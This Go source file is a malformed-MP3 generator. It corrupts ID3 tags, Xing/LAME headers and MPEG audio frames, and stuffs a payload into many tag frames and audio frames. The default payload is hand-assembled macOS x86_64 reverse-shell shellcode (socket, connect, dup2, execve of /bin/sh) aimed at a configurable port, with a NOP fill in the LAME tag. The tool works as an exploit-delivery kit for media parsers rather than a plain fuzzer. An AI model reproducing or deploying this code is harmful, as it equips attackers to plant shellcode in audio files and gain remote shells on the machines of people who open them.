package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
)

// Malform MP3 generator — produces intentionally malformed MP3 files
// targeting different stages of the audio pipeline:
//
//	 load-time:  corruption in ID3 tag headers, frame table, seek table,
//	            VBR/Xing/LAME headers. Parser reads these before any audio decoding.
//
//	 sampling-time: corruption in MPEG audio frame headers (sync, bitrate, sample rate),
//	            side information, granules, Huffman data. Decoder processes these during playback.

type id3Frame struct {
	ID   string
	Data []byte
}

func main() {
	mode := flag.String("mode", "", "load | sampling")
	input := flag.String("input", "rickymartin.mp3", "Base MP3 file")
	output := flag.String("output", "malformed.mp3", "Output file")
	payloadFile := flag.String("payload", "", "Binary payload file (shellcode)")
	port := flag.Int("port", 4444, "Callback port for embedded reverse shell")
	flag.Parse()

	if *mode == "" {
		fmt.Println("Uso: go run malform.go -mode <load|sampling> -input base.mp3 -output out.mp3 [-payload sc.bin] [-port 4444]")
		fmt.Println()
		fmt.Println("  load      — Malforma headers de carga (ID3, VBR/Xing, seek table)")
		fmt.Println("  sampling  — Malforma frames MPEG de audio (side info, granules, Huffman)")
		return
	}

	data, err := os.ReadFile(*input)
	if err != nil {
		fmt.Printf("Error leyendo %s: %v\n", *input, err)
		return
	}

	var payload []byte
	if *payloadFile != "" {
		payload, err = os.ReadFile(*payloadFile)
		if err != nil {
			fmt.Printf("Error leyendo payload: %v\n", err)
			return
		}
		fmt.Printf("[*] Payload cargado: %d bytes\n", len(payload))
	} else {
		payload = buildReverseShell(uint16(*port))
		fmt.Printf("[*] Reverse shell generado: %d bytes (puerto %d)\n", len(payload), *port)
	}

	var out []byte
	switch *mode {
	case "load":
		out = buildLoadTimeMalform(data, payload)
	case "sampling":
		out = buildSamplingTimeMalform(data, payload)
	default:
		fmt.Println("Mode desconocido:", *mode)
		return
	}

	if err := os.WriteFile(*output, out, 0644); err != nil {
		fmt.Printf("Error escribiendo: %v\n", err)
		return
	}
	fmt.Printf("[+] Escrito %s (%d bytes) — modo: %s\n", *output, len(out), *mode)
}

// ============================================================
// LOAD-TIME MALFORMATIONS
// Targets: ID3v2 tag with oversized/corrupted frames, stacked
// ID3 tags, fake VBR/Xing header, LAME tag overflow.
// Parser processes these BEFORE decoding any audio.
// ============================================================

func buildLoadTimeMalform(original []byte, payload []byte) []byte {
	audioData := stripID3(original)

	var buf []byte

	// --- Layer 1: Oversized ID3v2 tag with multiple malicious frames ---
	id3Header := make([]byte, 10)
	copy(id3Header[0:3], "ID3")
	id3Header[3] = 3
	id3Header[4] = 0
	id3Header[5] = 0x80 // unsynchronisation flag
	id3Header[6] = 0xFF
	id3Header[7] = 0xFF
	id3Header[8] = 0xFF
	id3Header[9] = 0xFF // placeholder syncsafe — will be fixed

	var id3Body []byte

	// Frame 1: COMM with payload as comment
	id3Body = append(id3Body, buildFrame("COMM", buildCOMMData(string(payload)))...)

	// Frame 2: TIT2 — massively oversized (claims 256KB), only provides 4KB
	tit2Header := make([]byte, 10)
	copy(tit2Header[0:4], "TIT2")
	binary.BigEndian.PutUint32(tit2Header[4:8], 0x00040000) // claims 262144
	tit2Header[8] = 0x80 // compression flag (rare, may confuse)
	tit2Header[9] = 0x40 // encryption flag
	id3Body = append(id3Body, tit2Header...)
	tit2data := make([]byte, 4096)
	for i := range tit2data {
		tit2data[i] = byte(i & 0xFF)
	}
	id3Body = append(id3Body, tit2data...)

	// Frame 3: WXXX (linked URL) with payload in URL field
	wxxxData := []byte{0x00, 'P', 'a', 'y', 'l', 'o', 'a', 'd', 0x00}
	wxxxData = append(wxxxData, payload...)
	if len(wxxxData) < 4096 {
		wxxxData = append(wxxxData, make([]byte, 4096-len(wxxxData))...)
	}
	id3Body = append(id3Body, buildFrame("WXXX", wxxxData)...)

	// Frame 4: APIC (attached picture) with shellcode in "image data"
	apicData := []byte{0x00, 'i', 'm', 'a', 'g', 'e', '/', 'j', 'p', 'e', 'g', 0x00, 0x03, 'C', 'o', 'v', 'e', 'r', 0x00}
	apicData = append(apicData, payload...)
	apicData = append(apicData, 0xFF, 0xD8, 0xFF, 0xE0) // fake JPEG SOI
	if len(apicData) < 8192 {
		apicData = append(apicData, make([]byte, 8192-len(apicData))...)
	}
	id3Body = append(id3Body, buildFrame("APIC", apicData)...)

	// Frame 5: PRIV with insane size (0x7FFFFFFF)
	privHeader := make([]byte, 10)
	copy(privHeader[0:4], "PRIV")
	binary.BigEndian.PutUint32(privHeader[4:8], 0x7FFFFFFF)
	privHeader[8] = 0x00
	privHeader[9] = 0x00
	id3Body = append(id3Body, privHeader...)
	id3Body = append(id3Body, []byte("exploit\x00")...)
	id3Body = append(id3Body, payload...)

	// Frame 6: MCDI (binary CD identifier) with payload
	mcdiData := make([]byte, 2048+len(payload))
	copy(mcdiData, payload)
	id3Body = append(id3Body, buildFrame("MCDI", mcdiData)...)

	// Frames 7-11: 5 duplicate COMM frames (parser may mishandle duplicates)
	for i := 0; i < 5; i++ {
		overflow := make([]byte, 2048)
		for j := range overflow {
			overflow[j] = byte(0x41 + (j % 26))
		}
		id3Body = append(id3Body, buildFrame("COMM", buildCOMMData(string(overflow)))...)
	}

	// Frame 12: USER (Terms of use) — long string payload
	userData := []byte{0x00, 'e', 'n', 'g'}
	userData = append(userData, payload...)
	if len(userData) < 4096 {
		userData = append(userData, make([]byte, 4096-len(userData))...)
	}
	id3Body = append(id3Body, buildFrame("USER", userData)...)

	// Frame 13: OWNE (Ownership frame) with payload in purchase data
	owneData := []byte{0x00, '2', '0', '2', '4', 0x00, 'C', 'y', 'b', 'e', 'r', 0x00}
	owneData = append(owneData, payload...)
	if len(owneData) < 2048 {
		owneData = append(owneData, make([]byte, 2048-len(owneData))...)
	}
	id3Body = append(id3Body, buildFrame("OWNE", owneData)...)

	// Frame 14: COMR (Commercial frame) — complex structure with payload
	comrData := []byte{0x00, 'U', 'S', 'D', 0x00, '2', '0', '2', '4', 0x00}
	comrData = append(comrData, []byte("https://x.com\x00")...)
	comrData = append(comrData, payload...)
	if len(comrData) < 4096 {
		comrData = append(comrData, make([]byte, 4096-len(comrData))...)
	}
	id3Body = append(id3Body, buildFrame("COMR", comrData)...)

	// Frame 15: RVA2 (Relative volume adjustment) — binary with payload
	rva2Data := []byte{0x00, 0x00, 0x01}
	rva2Data = append(rva2Data, payload...)
	id3Body = append(id3Body, buildFrame("RVA2", rva2Data)...)

	// Frame 16: EQU2 (Equalisation) — binary payload
	equ2Data := []byte{0x00}
	equ2Data = append(equ2Data, []byte("bass\x00")...)
	equ2Data = append(equ2Data, payload...)
	id3Body = append(id3Body, buildFrame("EQU2", equ2Data)...)

	// Fix syncsafe size to actual body length
	sync := encodeSyncsafe(uint32(len(id3Body)))
	id3Header[6] = sync[0]
	id3Header[7] = sync[1]
	id3Header[8] = sync[2]
	id3Header[9] = sync[3]

	buf = append(buf, id3Header...)
	buf = append(buf, id3Body...)

	// --- Layer 2: Fake VBR/Xing header ---
	// Many parsers look for Xing/Info right after ID3 tag
	buf = append(buf, []byte("Xing")...)
	buf = append(buf, []byte{0x00, 0x00, 0x00, 0x0F}...) // all flags set
	buf = append(buf, make([]byte, 4)...) // fake frames count
	buf = append(buf, make([]byte, 4)...) // fake bytes count

	// TOC: 100 bytes, embed payload
	toc := make([]byte, 100)
	n := copy(toc, payload)
	for i := n; i < 100; i++ {
		toc[i] = byte(i * 255 / 100)
	}
	buf = append(buf, toc...)
	buf = append(buf, 0xFF, 0xFF) // scale

	// --- Layer 3: LAME tag with payload in known offsets ---
	lameTag := make([]byte, 36)
	copy(lameTag[:9], "LAME3.99")
	if len(payload) > 0 {
		n := copy(lameTag[9:], payload)
		for i := n; i < 27; i++ {
			lameTag[9+i] = 0x90 // NOP fill
		}
	}
	buf = append(buf, lameTag...)

	// --- Layer 4: Second stacked ID3 tag (some parsers read it) ---
	buf = append(buf, id3Header...)
	truncated := len(id3Body)
	if truncated > 1024 {
		truncated = 1024
	}
	buf = append(buf, id3Body[:truncated]...)

	// --- Layer 5: Audio data with first 4 frame headers corrupted ---
	buf = append(buf, audioData...)

	offset := findFirstMPEGFrame(buf)
	if offset >= 0 {
		for i := 0; i < 4 && offset+i*4+4 < len(buf); i++ {
			f := offset + i*4
			buf[f] = 0xFF
			buf[f+1] = 0xFB | (byte(i) << 3)
			buf[f+2] = 0xFF // invalid bitrate
			buf[f+3] = 0x00
		}
	}

	return buf
}

// ============================================================
// SAMPLING-TIME MALFORMATIONS
// Targets: MPEG frame content — side info, scalefactors,
// Huffman coded data, bit reservoir, granule structures.
// Decoder processes these DURING actual audio rendering.
// ============================================================

func buildSamplingTimeMalform(original []byte, payload []byte) []byte {
	audioData := stripID3(original)

	var buf []byte

	// Small clean ID3 tag so file loads normally
	cleanComm := buildCOMMData("OK")
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: cleanComm}})
	buf = append(buf, tag...)

	frames := parseMPEGFrames(audioData)
	fmt.Printf("[*] Encontrados %d frames MPEG en audio\n", len(frames))

	if len(frames) == 0 {
		fmt.Println("[*] No se pudieron parsear frames, generando sintéticos...")
		buf = append(buf, buildSyntheticCorruptFrames(payload)...)
		return buf
	}

	plen := len(payload)

	for i, frame := range frames {
		if i >= len(frames)-1 {
			// Keep last frame intact so decoder can finish
			buf = append(buf, frame...)
			continue
		}

		f := make([]byte, len(frame))
		copy(f, frame)

		switch i % 6 {
		case 0:
			// Corrupt bitrate to reserved value (15)
			f[2] = (f[2] & 0x0F) | 0xF0

		case 1:
			// Inject payload into frame body (side info / granule)
			mid := (len(f) - 10) / 2
			if mid < 0 {
				mid = 4
			}
			if mid+plen <= len(f) {
				copy(f[mid:mid+plen], payload)
			}

		case 2:
			// Corrupt sample rate to reserved (11)
			f[2] = (f[2] | 0x0C)

		case 3:
			// Flip padding/private bits + XOR payload into granule data
			f[2] ^= 0x02
			f[2] ^= 0x01
			for j := 4; j < imin(len(f), 4+plen*4); j++ {
				f[j] = payload[(j-4)%plen] ^ 0x55
			}

		case 4:
			// Free-format bitrate (index 0) — decoder may allocate huge buffer
			f[2] = f[2] & 0x0F

		case 5:
			// Force joint stereo + corrupt mode extension
			f[3] = (f[3] & 0x3F) | 0xC0
			f[3] ^= 0x30
			// Inject payload into ancillary data area (end of frame)
			if len(f) > 20 {
				ancStart := len(f) - plen - 2
				if ancStart < 10 {
					ancStart = 10
				}
				if ancStart+plen <= len(f) {
					copy(f[ancStart:ancStart+plen], payload)
				}
			}
		}

		// Ensure sync word stays valid
		f[0] = 0xFF
		f[1] = f[1] | 0xE0

		buf = append(buf, f...)
	}

	return buf
}

// ============================================================
// HELPERS
// ============================================================

func buildFrame(id string, data []byte) []byte {
	if len(id) != 4 {
		return nil
	}
	hdr := make([]byte, 10)
	copy(hdr[0:4], []byte(id))
	binary.BigEndian.PutUint32(hdr[4:8], uint32(len(data)))
	return append(hdr, data...)
}

func createID3Tag(frames []id3Frame) []byte {
	var body []byte
	for _, fr := range frames {
		if len(fr.ID) != 4 {
			continue
		}
		sz := uint32(len(fr.Data))
		hdr := make([]byte, 10)
		copy(hdr[0:4], []byte(fr.ID))
		binary.BigEndian.PutUint32(hdr[4:8], sz)
		body = append(body, hdr...)
		body = append(body, fr.Data...)
	}
	hdr := make([]byte, 10)
	copy(hdr[0:3], "ID3")
	hdr[3] = 3
	hdr[4] = 0
	sync := encodeSyncsafe(uint32(len(body)))
	copy(hdr[6:10], sync)
	return append(hdr, body...)
}

func buildCOMMData(text string) []byte {
	data := make([]byte, 0, 1+3+len(text)+20)
	data = append(data, 0x00)
	data = append(data, 'e', 'n', 'g')
	data = append(data, []byte("ID3Test\x00")...)
	data = append(data, []byte(text)...)
	return data
}

func encodeSyncsafe(size uint32) []byte {
	b := make([]byte, 4)
	b[0] = byte((size >> 21) & 0x7F)
	b[1] = byte((size >> 14) & 0x7F)
	b[2] = byte((size >> 7) & 0x7F)
	b[3] = byte(size & 0x7F)
	return b
}

func decodeSyncsafe(b []byte) uint32 {
	if len(b) < 4 {
		return 0
	}
	return ((uint32(b[0]) & 0x7f) << 21) |
		((uint32(b[1]) & 0x7f) << 14) |
		((uint32(b[2]) & 0x7f) << 7) |
		(uint32(b[3]) & 0x7f)
}

func stripID3(data []byte) []byte {
	if len(data) < 10 || string(data[:3]) != "ID3" {
		return data
	}
	size := decodeSyncsafe(data[6:10])
	end := 10 + int(size)
	if end > len(data) {
		end = len(data)
	}
	return data[end:]
}

func findFirstMPEGFrame(data []byte) int {
	for i := 0; i+4 <= len(data); i++ {
		if data[i] == 0xFF && (data[i+1]&0xE0) == 0xE0 {
			return i
		}
	}
	return -1
}

func parseMPEGFrames(data []byte) [][]byte {
	var frames [][]byte
	start := findFirstMPEGFrame(data)
	if start < 0 {
		return frames
	}

	pos := start
	for pos+4 <= len(data) {
		if data[pos] != 0xFF || (data[pos+1]&0xE0) != 0xE0 {
			pos++
			continue
		}

		header := binary.BigEndian.Uint32(data[pos : pos+4])
		version := (header >> 19) & 0x3
		layer := (header >> 17) & 0x3
		bitrateIdx := (header >> 12) & 0xF
		sampleIdx := (header >> 10) & 0x3
		padding := (header >> 9) & 0x1

		if version == 1 && layer == 0 {
			pos++
			continue
		}

		frameSize := calcFrameSize(version, layer, bitrateIdx, sampleIdx, padding)
		if frameSize <= 0 || pos+frameSize > len(data) {
			pos++
			continue
		}

		frames = append(frames, data[pos:pos+frameSize])
		pos += frameSize
	}

	return frames
}

func calcFrameSize(version, layer, bitrateIdx, sampleIdx, padding uint32) int {
	// Bitrate table indexed [version][layerIdx][bitrateIdx]
	// version: 0=MPEG1, 1=MPEG2/2.5
	// layerIdx: 0=LayerIII, 1=LayerII, 2=LayerI
	var layerIdx uint32
	switch layer {
	case 3:
		layerIdx = 2 // Layer I
	case 2:
		layerIdx = 1 // Layer II
	case 1:
		layerIdx = 0 // Layer III
	default:
		return 0
	}

	// MPEG 1 bitrates (kbps) per layer
	brMpeg1 := [3][16]int{
		// Layer III
		{0, 32, 40, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 0},
		// Layer II
		{0, 32, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 384, 0},
		// Layer I
		{0, 32, 64, 96, 128, 160, 192, 224, 256, 288, 320, 352, 384, 416, 448, 0},
	}
	// MPEG 2/2.5 bitrates (kbps)
	brMpeg2 := [3][16]int{
		{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0},
		{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0},
		{0, 32, 48, 56, 64, 80, 96, 112, 128, 144, 160, 176, 192, 224, 256, 0},
	}

	srMpeg1 := [4]int{44100, 48000, 32000, 0} // index 3 = reserved
	srMpeg2 := [4]int{22050, 24000, 16000, 0}

	var vIdx uint32
	if version == 3 {
		vIdx = 0
	} else {
		vIdx = 1
	}

	if bitrateIdx == 0 || bitrateIdx == 15 {
		return 0 // free format or bad
	}
	if sampleIdx == 3 {
		return 0 // reserved
	}

	var bitrate int
	if vIdx == 0 {
		bitrate = brMpeg1[layerIdx][bitrateIdx]
	} else {
		bitrate = brMpeg2[layerIdx][bitrateIdx]
	}
	if bitrate == 0 {
		return 0
	}

	var sampleRate int
	if vIdx == 0 {
		sampleRate = srMpeg1[sampleIdx]
	} else {
		sampleRate = srMpeg2[sampleIdx]
	}
	if sampleRate == 0 {
		return 0
	}

	if layerIdx == 2 { // Layer I
		return (12*bitrate*1000/sampleRate + int(padding)) * 4
	}
	// Layer II / III
	return 144*bitrate*1000/sampleRate + int(padding)
}

func buildSyntheticCorruptFrames(payload []byte) []byte {
	var buf []byte
	plen := len(payload)

	for i := 0; i < 20; i++ {
		frame := make([]byte, 417) // typical MP3 frame

		frame[0] = 0xFF
		frame[1] = 0xFB
		frame[2] = 0x90
		frame[3] = 0x00

		if plen > 0 && i < plen {
			frame[6+i%100] = payload[i%plen]
		}

		if i%5 == 0 {
			for j := 50; j < 150 && j < len(frame); j++ {
				frame[j] = 0xFF
			}
		}

		if i%3 == 0 && plen > 0 {
			start := 20 + (i*37)%200
			end := start + plen
			if end > len(frame) {
				end = len(frame)
			}
			if start < end {
				copy(frame[start:end], payload[:end-start])
			}
		}

		buf = append(buf, frame...)
	}

	return buf
}

func imin(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// buildReverseShell generates macOS x86_64 reverse shell to 127.0.0.1:<port>
func buildReverseShell(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)

	var sc []byte

	// socket(AF_INET=2, SOCK_STREAM=1, 0)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02, // mov rax, 0x2000061
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00, // mov rdi, 2
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00, // mov rsi, 1
		0x48, 0x31, 0xd2, // xor rdx, rdx
		0x0f, 0x05, // syscall
		0x48, 0x89, 0xc7, // mov rdi, rax
		0x49, 0x89, 0xc5, // mov r13, rax
	)

	// connect(fd, {AF_INET, port, 127.0.0.1}, 16)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02, // mov rax, 0x2000062
		0x48, 0x31, 0xf6, // xor rsi, rsi
		0x56, // push rsi
		0x66, 0x68, portBE[0], portBE[1], // push word <port>
		0x66, 0x6a, 0x02, // push word AF_INET
		0x48, 0x89, 0xe6, // mov rsi, rsp
		0xb2, 0x10, // mov dl, 16
		0x0f, 0x05, // syscall
	)

	// dup2(fd, 0)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x4c, 0x89, 0xef,
		0x48, 0x31, 0xf6,
		0x0f, 0x05,
	)

	// dup2(fd, 1)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,
		0x0f, 0x05,
	)

	// dup2(fd, 2)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x02, 0x00, 0x00, 0x00,
		0x0f, 0x05,
	)

	// execve("/bin/sh", NULL, NULL)
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,
		0xeb, 0x0d, // jmp +13
		0xe8, 0xf2, 0xff, 0xff, 0xff, // call -14
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, // "/bin/sh\0"
		0x5f, // pop rdi
		0x48, 0x31, 0xf6, // xor rsi, rsi
		0x48, 0x31, 0xd2, // xor rdx, rdx
		0x0f, 0x05, // syscall
	)

	return sc
}
